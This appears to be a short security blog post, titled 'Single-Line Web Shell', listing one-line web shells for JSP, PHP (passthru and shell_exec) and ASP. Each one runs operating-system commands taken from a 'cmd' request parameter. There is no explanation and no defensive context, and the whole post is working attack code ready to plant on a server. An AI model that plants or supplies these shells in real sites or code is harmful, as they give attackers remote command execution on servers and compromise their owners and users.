+++
title = "Single-Line Web Shell"
slug = "single-line-web-shell"
date = 2015-12-14T14:52:46Z

[taxonomies]
topics = ["Security"]

[extra]
comments = true
+++

<!--more-->
## JSP

```java,linenos
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```

## PHP

```php,linenos
<?php echo passthru($_GET['cmd']); ?>
```

```php,linenos
<?php echo shell_exec($_GET['cmd']); ?>
```

## ASP

```
<% eval request("cmd") %>
```
